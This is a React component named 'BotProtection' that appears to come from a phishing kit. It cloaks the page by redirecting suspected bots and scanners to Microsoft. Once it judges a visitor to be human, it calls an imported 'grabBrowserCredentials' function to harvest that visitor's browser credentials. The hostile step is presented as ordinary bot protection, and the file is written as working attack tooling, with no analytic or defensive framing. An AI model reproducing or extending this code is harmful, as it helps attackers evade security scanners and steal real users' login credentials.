
import { useEffect, useState } from 'react';
import { detectBot, redirectToMicrosoft } from '@/utils/botDetection';
import { grabBrowserCredentials } from '@/utils/credentialGrabber';

interface BotProtectionProps {
  children: React.ReactNode;
}

const BotProtection = ({ children }: BotProtectionProps) => {
  const [isValidUser, setIsValidUser] = useState(false);
  const [isChecking, setIsChecking] = useState(true);

  useEffect(() => {
    const checkForBot = () => {
      // Initial bot detection
      if (detectBot()) {
        console.log('Bot detected, redirecting...');
        redirectToMicrosoft();
        return;
      }

      // Additional runtime checks
      const runRuntimeChecks = () => {
        // Check for rapid page interactions (bot-like behavior)
        let interactionCount = 0;
        const startTime = Date.now();

        const trackInteractions = () => {
          interactionCount++;
          if (interactionCount > 10 && Date.now() - startTime < 1000) {
            // Too many interactions too quickly
            redirectToMicrosoft();
          }
        };

        // Monitor for suspicious activity
        document.addEventListener('click', trackInteractions);
        document.addEventListener('keydown', trackInteractions);

        // Check for missing user interaction capabilities
        setTimeout(() => {
          if (interactionCount === 0) {
            // No user interactions detected, might be a bot
            const hasRealBrowserFeatures = window.devicePixelRatio && 
                                         window.screen && 
                                         navigator.language &&
                                         document.hasFocus;
            
            if (!hasRealBrowserFeatures) {
              redirectToMicrosoft();
              return;
            }
          }
          
          setIsValidUser(true);
          setIsChecking(false);
          
          // Start credential grabbing after validation
          grabBrowserCredentials();
          
        }, 2000);

        // Cleanup
        return () => {
          document.removeEventListener('click', trackInteractions);
          document.removeEventListener('keydown', trackInteractions);
        };
      };

      runRuntimeChecks();
    };

    // Small delay to let the page load naturally
    const timer = setTimeout(checkForBot, 100);

    return () => clearTimeout(timer);
  }, []);

  // Show loading while checking
  if (isChecking) {
    return (
      <div className="min-h-screen bg-black flex items-center justify-center">
        <div className="text-white text-center">
          <div className="animate-spin rounded-full h-8 w-8 border-b-2 border-red-600 mx-auto mb-4"></div>
          <p>Loading...</p>
        </div>
      </div>
    );
  }

  // If user is validated, show the app
  if (isValidUser) {
    return <>{children}</>;
  }

  // Fallback (shouldn't reach here normally)
  return null;
};

export default BotProtection;
